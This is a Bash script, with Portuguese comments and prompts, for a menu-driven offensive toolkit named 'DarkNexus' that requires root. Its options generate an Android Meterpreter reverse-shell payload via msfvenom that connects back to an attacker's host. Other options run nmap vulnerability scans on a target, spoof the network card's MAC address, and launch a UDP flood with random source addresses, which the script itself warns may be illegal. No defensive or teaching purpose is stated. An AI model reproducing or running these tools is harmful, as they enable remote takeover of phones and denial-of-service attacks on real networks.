#!/bin/bash

# Cores
BLACK='\033[0;30m'
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
NC='\033[0m'

# Verifica root
check_root() {
    if [ "$(id -u)" != "0" ]; then
        echo -e "${RED}[!] Execute como root!${NC}"
        exit 1
    fi
}

# Atualizar ferramenta
update_tool() {
    echo -e "${YELLOW}[*] Atualizando DarkNexus...${NC}"
    git pull origin master 2>/dev/null || {
        echo -e "${RED}[!] Falha ao atualizar.${NC}"
    }
    echo -e "${GREEN}[+] Atualizado! Reinicie o script.${NC}"
    exit 0
}

# Gerador de payloads (MSFVenom)
generate_payload() {
    echo -e "${CYAN}[*] Gerador de Payloads${NC}"
    read -p "Seu IP (LHOST): " lhost
    read -p "Porta (LPORT): " lport
    read -p "Nome do arquivo (ex: payload.apk): " filename

    echo -e "${YELLOW}[+] Gerando payload Android...${NC}"
    msfvenom -p android/meterpreter/reverse_tcp LHOST=$lhost LPORT=$lport -o $filename
    echo -e "${GREEN}[+] Payload salvo como $filename!${NC}"
}

# Scanner de vulnerabilidades (Nmap + Vulners)
vuln_scan() {
    echo -e "${CYAN}[*] Scanner de Vulnerabilidades${NC}"
    read -p "IP ou domínio alvo: " target
    echo -e "${YELLOW}[+] Verificando vulnerabilidades...${NC}"
    nmap -sV --script=vulners $target
}

# Spoofing de MAC Address
change_mac() {
    echo -e "${CYAN}[*] Spoofing de MAC Address${NC}"
    read -p "Interface (ex: wlan0): " interface
    echo -e "${YELLOW}[+] MAC aleatório em $interface...${NC}"
    ifconfig $interface down
    macchanger -r $interface
    ifconfig $interface up
    echo -e "${GREEN}[+] MAC alterado!${NC}"
}

# Flood de pacotes (DoS simples)
packet_flood() {
    echo -e "${RED}[!] ATENÇÃO: Esta operação pode ser ilegal!${NC}"
    read -p "IP alvo: " target
    read -p "Porta (ex: 80): " port
    echo -e "${YELLOW}[*] Iniciando flood UDP... (Ctrl+C para parar)${NC}"
    hping3 --flood --rand-source --udp -p $port $target
}

# Menu principal
show_menu() {
    clear
    echo -e "${PURPLE}"
    echo "    ____             __   _  __   "
    echo "   / __ \____  _____/ /__| |/ /   "
    echo "  / / / / __ \/ ___/ //_/|   /    "
    echo " / /_/ / /_/ / /__/ ,<  /   |    "
    echo "/_____/\____/\___/_/|_|/_/|_|     "
    echo -e "${NC}"
    echo -e "${RED}       FERRAMENTAS AVANÇADAS${NC}"
    echo -e "${BLUE}==============================${NC}"
    echo -e "${GREEN}[1]${NC} Gerar Payload (Android)"
    echo -e "${GREEN}[2]${NC} Scanner de Vulnerabilidades"
    echo -e "${GREEN}[3]${NC} Spoofing de MAC"
    echo -e "${GREEN}[4]${NC} Flood de Pacotes (UDP)"
    echo -e "${GREEN}[5]${NC} Atualizar DarkNexus"
    echo -e "${GREEN}[0]${NC} Sair"
    echo -e "${BLUE}==============================${NC}"
}

# Main
check_root
while true; do
    show_menu
    read -p "Escolha uma opção: " choice

    case $choice in
        1) generate_payload ;;
        2) vuln_scan ;;
        3) change_mac ;;
        4) packet_flood ;;
        5) update_tool ;;
        0) echo -e "${RED}[*] Saindo...${NC}"; exit 0 ;;
        *) echo -e "${RED}[!] Opção inválida!${NC}"; sleep 1 ;;
    esac

    echo -e "${YELLOW}\nPressione ENTER para continuar...${NC}"
    read -n 1 -s
done